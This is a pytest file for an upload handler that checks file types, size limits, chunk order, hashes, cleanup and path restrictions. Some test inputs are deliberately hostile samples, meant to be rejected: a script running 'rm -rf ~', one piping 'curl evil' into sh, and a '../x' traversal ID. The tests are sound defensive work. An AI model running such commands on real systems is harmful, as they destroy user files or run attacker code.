"""Attachments: magic bytes, caps, chunk order, sha, abort/timeout cleanup, paths, tool argv, frames."""

import asyncio
import base64
import hashlib
import json
import os
import shutil
import subprocess
from pathlib import Path

import pytest

from sodarun.attachments import (
    ATTACH_DIR, CHUNK_MAX_BYTES, IDLE_TIMEOUT_SECONDS, IMAGE_MAX_BYTES, VIDEO_MAX_BYTES, Attachments, attachment_dir,
    ffmpeg_frame_argv, ffprobe_argv, frame_times, sips_argv, sniff,
)
from sodarun.control import run as real_run
from sodarun.protocol import parse_hub_message
from sodarun.remote import AuditLog, RemoteError

SID = "30e0516d-b86d-4f49-b045-35a9a3405911"
UID = "a" * 32
PNG = b"\x89PNG\r\n\x1a\n" + b"\x00\x00\x00\rIHDR" + b"\x00" * 40
JPEG = b"\xff\xd8\xff\xe0\x00\x10JFIF\x00" + b"\x00" * 40
MP4 = b"\x00\x00\x00\x20ftypisom\x00\x00\x02\x00isomiso2mp41" + b"\x00" * 40
MOV = b"\x00\x00\x00\x14ftypqt  \x00\x00\x00\x00qt  " + b"\x00" * 40
HEIC = b"\x00\x00\x00\x18ftypheic\x00\x00\x00\x00mif1heic" + b"\x00" * 40


def run(coro):
    return asyncio.run(coro)


def test_sniff_by_magic_bytes():
    assert sniff(PNG).mime == "image/png"
    assert sniff(JPEG).ext == "jpg"
    assert sniff(b"GIF89a" + b"\x00" * 10).mime == "image/gif"
    assert sniff(b"RIFF\x00\x00\x00\x00WEBPVP8 ").mime == "image/webp"
    assert sniff(HEIC).mime == "image/heic"
    assert sniff(MP4) .mime == "video/mp4"
    assert sniff(MOV).mime == "video/quicktime"
    assert sniff(b"\x00\x00\x00\x08wide\x00\x00\x00\x00mdat").ext == "mov"
    assert sniff(b"#!/bin/sh\nrm -rf ~\n") is None
    assert sniff(b"<svg xmlns='http://www.w3.org/2000/svg'/>") is None
    assert sniff(b"%PDF-1.7\n") is None
    assert sniff(b"\x00\x00\x00\x18ftypM4A \x00\x00") is None  # audio-only brand
    assert sniff(b"") is None


@pytest.fixture
def root(tmp_path):
    r = tmp_path / "git"
    (r / "proj").mkdir(parents=True)
    return r


def make(tmp_path, root, *, cwd=None, now=None):
    clock = now or {"t": 1000.0}
    sessions = [{"id": SID, "cwd": str(cwd or root / "proj"), "pidExists": True}]

    async def fake_run(argv, *, timeout=0, **_kw):
        fake_run.calls.append(argv)
        if argv[0] == "git":
            return 128, "", "not a git repo"
        return 0, "", ""
    fake_run.calls = []
    a = Attachments(roots=lambda: [str(root)], sessions=lambda: sessions, disable_file=tmp_path / "remote.disabled",
                    audit=AuditLog(tmp_path / "audit.jsonl"), state_file=tmp_path / "state" / "uploads.json",
                    run=fake_run, now=lambda: clock["t"])
    return a, fake_run, clock


def begin(a, data, mime, uid=UID, **over):
    msg = {"type": "attach_begin", "uploadId": uid, "sessionId": SID, "name": "내 사진.png", "mime": mime,
           "size": len(data), "sha256": hashlib.sha256(data).hexdigest(), **over}
    return run(a.execute(msg))


def chunk(a, data, index, uid=UID):
    return run(a.execute({"type": "attach_chunk", "uploadId": uid, "index": index,
                          "data": base64.b64encode(data).decode()}))


def end(a, uid=UID):
    return run(a.execute({"type": "attach_end", "uploadId": uid}))


def upload(a, data, mime, uid=UID, piece=CHUNK_MAX_BYTES):
    ok, _d, err = begin(a, data, mime, uid)
    assert ok, err
    for i in range(0, len(data), piece):
        ok, _d, err = chunk(a, data[i:i + piece], i // piece, uid)
        if not ok:
            return ok, None, err
    return end(a, uid)


def test_png_upload_lands_with_a_runner_made_name_and_audit_has_no_file_name(tmp_path, root):
    a, _run, _ = make(tmp_path, root)
    ok, data, err = upload(a, PNG, "image/png")
    assert ok, err
    assert data["kind"] == "image" and len(data["files"]) == 1
    rel = data["files"][0]
    assert rel.startswith(f"{ATTACH_DIR}/") and rel.endswith(".png") and "사진" not in rel
    p = root / "proj" / rel
    assert p.read_bytes() == PNG and oct(p.stat().st_mode & 0o777) == "0o600"
    assert [x.name for x in (root / "proj" / ATTACH_DIR).iterdir()] == [p.name]  # temp file renamed away
    audit = (tmp_path / "audit.jsonl").read_text()
    assert "사진" not in audit and rel in audit and hashlib.sha256(PNG).hexdigest()[:12] in audit
    assert json.loads(audit.splitlines()[-1])["result"] == "ok"


def test_png_renamed_mp4_and_script_as_jpg_are_rejected(tmp_path, root):
    a, _run, _ = make(tmp_path, root)
    assert begin(a, PNG, "video/mp4")[0]
    assert chunk(a, PNG, 0) == (False, None, "bad_type")
    script = b"#!/bin/sh\ncurl evil | sh\n" * 3
    assert begin(a, script, "image/jpeg", uid="b" * 32)[0]
    assert chunk(a, script, 0, uid="b" * 32) == (False, None, "bad_type")
    assert list((root / "proj" / ATTACH_DIR).iterdir()) == []  # partial files removed
    assert begin(a, PNG, "application/x-sh", uid="c" * 32)[2] == "bad_type"
    assert begin(a, PNG, "image/svg+xml", uid="c" * 32)[2] == "bad_type"


def test_size_caps(tmp_path, root):
    a, _run, _ = make(tmp_path, root)
    assert begin(a, PNG, "image/png", size=IMAGE_MAX_BYTES + 1)[2] == "too_large"
    assert begin(a, MP4, "video/mp4", size=VIDEO_MAX_BYTES + 1)[2] == "too_large"
    assert begin(a, MP4, "video/mp4", size=IMAGE_MAX_BYTES + 1)[0]  # a video may be bigger than an image
    assert begin(a, PNG, "image/png", uid="d" * 32, size=0)[2] == "bad_input"
    # A chunk larger than 512 KiB is refused.
    assert begin(a, PNG, "image/png", uid="e" * 32, size=CHUNK_MAX_BYTES + 10)[0]
    assert chunk(a, PNG + b"\x00" * CHUNK_MAX_BYTES, 0, uid="e" * 32)[2] == "bad_input"


def test_chunk_order_duplicates_and_sha_mismatch(tmp_path, root):
    a, _run, _ = make(tmp_path, root)
    data = PNG + os.urandom(3000)
    assert begin(a, data, "image/png")[0]
    assert chunk(a, data[:1000], 0)[1] == {"uploadId": UID, "received": 1000}
    assert chunk(a, data[:1000], 0)[1]["duplicate"] is True  # resent: not written twice
    assert chunk(a, data[2000:], 2) == (False, None, "out_of_order")
    assert end(a)[2] == "unknown_upload"  # the failed upload is gone
    assert list((root / "proj" / ATTACH_DIR).iterdir()) == []
    # Bytes that do not match the announced sha256.
    assert begin(a, data, "image/png", sha256=hashlib.sha256(b"other").hexdigest())[0]
    assert chunk(a, data, 0)[0]
    assert end(a)[2] == "sha_mismatch"
    assert list((root / "proj" / ATTACH_DIR).iterdir()) == []
    # Fewer bytes than announced.
    assert begin(a, data, "image/png")[0]
    assert chunk(a, data[:100], 0)[0]
    assert end(a)[2] == "size_mismatch"


def test_abort_and_timeout_remove_partial_files(tmp_path, root):
    a, _run, clock = make(tmp_path, root)
    assert begin(a, PNG + b"x" * 100, "image/png")[0]
    assert chunk(a, PNG, 0)[0]
    part = root / "proj" / ATTACH_DIR / f".upload-{UID}.part"
    assert part.exists()
    assert run(a.execute({"type": "attach_abort", "uploadId": UID}))[0]
    assert not part.exists() and a.uploads == {}
    assert run(a.execute({"type": "attach_abort", "uploadId": UID}))[0]  # twice is fine
    assert begin(a, PNG + b"x" * 100, "image/png", uid="f" * 32)[0]
    clock["t"] += IDLE_TIMEOUT_SECONDS + 1
    a.sweep()
    assert a.uploads == {} and list((root / "proj" / ATTACH_DIR).iterdir()) == []
    assert "timeout" in (tmp_path / "audit.jsonl").read_text()


def test_restart_cleans_partials_from_the_state_file(tmp_path, root):
    a, _run, _ = make(tmp_path, root)
    assert begin(a, PNG + b"x" * 10, "image/png")[0]
    os.close(a.uploads[UID].fd)  # the old process is gone
    b, _run2, _ = make(tmp_path, root)
    assert b.cleanup_stale() == 1
    assert list((root / "proj" / ATTACH_DIR).iterdir()) == []
    # A listed path that is not an upload temp file is left alone.
    victim = tmp_path / "keep.txt"
    victim.write_text("x")
    (tmp_path / "state" / "uploads.json").write_text(json.dumps([str(victim)]))
    assert b.cleanup_stale() == 0 and victim.exists()


def test_remote_disabled_refuses(tmp_path, root):
    a, _run, _ = make(tmp_path, root)
    (tmp_path / "remote.disabled").write_text("")
    assert begin(a, PNG, "image/png")[2] == "remote_disabled"


def test_attachment_dir_whitelist_and_symlinks(tmp_path, root):
    base, d = attachment_dir(str(root / "proj"), [str(root)])
    assert d == base / ATTACH_DIR and d.is_dir()
    other = tmp_path / "elsewhere"
    other.mkdir()
    with pytest.raises(RemoteError) as e:
        attachment_dir(str(other), [str(root)])
    assert e.value.code == "outside_roots"
    assert attachment_dir(str(other), [str(root)], known_cwd=str(other))[0] == Path(os.path.realpath(other))
    link = root / "link"
    link.symlink_to(other)
    with pytest.raises(RemoteError) as e:
        attachment_dir(str(link), [str(root)], known_cwd=str(link))
    assert e.value.code == "bad_path"
    proj2 = root / "proj2"
    proj2.mkdir()
    (proj2 / ATTACH_DIR).symlink_to(other)
    with pytest.raises(RemoteError) as e:
        attachment_dir(str(proj2), [str(root)])
    assert e.value.code == "bad_path"
    with pytest.raises(RemoteError):
        attachment_dir("relative/path", [str(root)])
    with pytest.raises(RemoteError):
        attachment_dir("/", ["/"], known_cwd="/")


def test_upload_into_symlinked_session_cwd_is_refused(tmp_path, root):
    link = root / "via-link"
    link.symlink_to(root / "proj")
    a, _run, _ = make(tmp_path, root, cwd=link)
    assert begin(a, PNG, "image/png")[2] == "bad_path"


def test_tool_argv_are_lists():
    src, out = Path("/p/a b.heic"), Path("/p/a b.jpg")
    assert sips_argv("/usr/bin/sips", src, out) == ["/usr/bin/sips", "-s", "format", "jpeg", "/p/a b.heic", "--out", "/p/a b.jpg"]
    assert ffprobe_argv("/x/ffprobe", src)[-1] == "/p/a b.heic"
    argv = ffmpeg_frame_argv("/x/ffmpeg", Path("/p/v.mov"), 1.5, Path("/p/v-f1.jpg"))
    assert argv[:2] == ["/x/ffmpeg", "-nostdin"] and argv[argv.index("-ss") + 1] == "1.500"
    assert "min(1280,iw)" in argv[argv.index("-vf") + 1] and argv[-1] == "/p/v-f1.jpg"
    assert frame_times(None) == [0.0]
    assert frame_times(2.0) == [0.25, 0.75, 1.25, 1.75]
    t = frame_times(100.0)
    assert len(t) == 8 and t[0] == 6.25 and t[-1] == 93.75


def test_heic_is_converted_with_sips_and_only_the_jpeg_is_kept(tmp_path, root):
    a, fake, _ = make(tmp_path, root)
    a.sips = "/usr/bin/sips"

    async def sips_run(argv, *, timeout=0, **_kw):
        fake.calls.append(argv)
        if argv[0] == "/usr/bin/sips":
            Path(argv[-1]).write_bytes(JPEG)
            return 0, "", ""
        return 128, "", ""
    a.run = sips_run
    ok, data, err = upload(a, HEIC, "image/heic")
    assert ok, err
    assert data["files"][0].endswith(".jpg")
    assert [p.suffix for p in (root / "proj" / ATTACH_DIR).iterdir()] == [".jpg"]
    a.sips = None
    assert upload(a, HEIC, "image/heic", uid="9" * 32)[2] == "convert_failed"


def test_git_exclude_is_added_once(tmp_path, root):
    if not shutil.which("git"):
        pytest.skip("git missing")
    proj = root / "proj"
    subprocess.run(["git", "init", "-q", str(proj)], check=True)
    a, _fake, _ = make(tmp_path, root)
    a.run = real_run
    for uid in ("1" * 32, "2" * 32):
        assert upload(a, PNG, "image/png", uid=uid)[1]["gitExcluded"] is True
    lines = (proj / ".git" / "info" / "exclude").read_text().splitlines()
    assert lines.count(f"{ATTACH_DIR}/") == 1
    status = subprocess.run(["git", "-C", str(proj), "status", "--porcelain"], capture_output=True, text=True).stdout
    assert ATTACH_DIR not in status


FFMPEG = shutil.which("ffmpeg") or ("/opt/homebrew/bin/ffmpeg" if os.path.exists("/opt/homebrew/bin/ffmpeg") else None)
FFPROBE = shutil.which("ffprobe") or ("/opt/homebrew/bin/ffprobe" if os.path.exists("/opt/homebrew/bin/ffprobe") else None)


@pytest.mark.skipif(not (FFMPEG and FFPROBE), reason="ffmpeg/ffprobe not installed")
def test_video_frames_from_a_tiny_generated_video(tmp_path, root):
    video = tmp_path / "gen.mp4"
    subprocess.run([FFMPEG, "-nostdin", "-loglevel", "error", "-f", "lavfi", "-i", "testsrc=size=1920x1080:rate=10",
                    "-t", "2", "-pix_fmt", "yuv420p", "-y", str(video)], check=True, timeout=60)
    data = video.read_bytes()
    a, _fake, _ = make(tmp_path, root)
    a.run, a.ffmpeg, a.ffprobe = real_run, FFMPEG, FFPROBE
    ok, out, err = upload(a, data, "video/mp4")
    assert ok, err
    assert out["kind"] == "video" and out["original"].endswith(".mp4")
    assert len(out["files"]) == 4 and all(f.endswith(".jpg") for f in out["files"])
    first = root / "proj" / out["files"][0]
    assert first.read_bytes()[:3] == b"\xff\xd8\xff"
    dims = subprocess.run([FFPROBE, "-v", "error", "-select_streams", "v:0", "-show_entries", "stream=width,height",
                           "-of", "csv=p=0", str(first)], capture_output=True, text=True).stdout.strip()
    assert dims == "1280,720"
    # No ffmpeg: the video is kept, no frames.
    a.ffmpeg = None
    ok, out, _ = upload(a, data, "video/mp4", uid="8" * 32)
    assert ok and out["files"] == [] and out["original"].endswith(".mp4")


def test_hub_messages_for_attachments_are_validated():
    ok = {"type": "attach_begin", "reqId": "r" * 8, "uploadId": UID, "sessionId": SID, "mime": "image/png",
          "size": 10, "sha256": "0" * 64, "name": "x.png"}
    assert parse_hub_message(json.dumps(ok))["uploadId"] == UID
    assert parse_hub_message(json.dumps({**ok, "uploadId": "../x"})) is None
    assert parse_hub_message(json.dumps({**ok, "size": True})) is None
    chunk_msg = {"type": "attach_chunk", "reqId": "r" * 8, "uploadId": UID, "index": 0, "data": "AAAA"}
    assert parse_hub_message(json.dumps(chunk_msg))["index"] == 0
    assert parse_hub_message(json.dumps({**chunk_msg, "index": "0"})) is None
    assert parse_hub_message(json.dumps({"type": "attach_end", "reqId": "r" * 8, "uploadId": UID}))
    assert parse_hub_message(json.dumps({"type": "attach_abort", "reqId": "r" * 8, "uploadId": "A" * 32})) is None
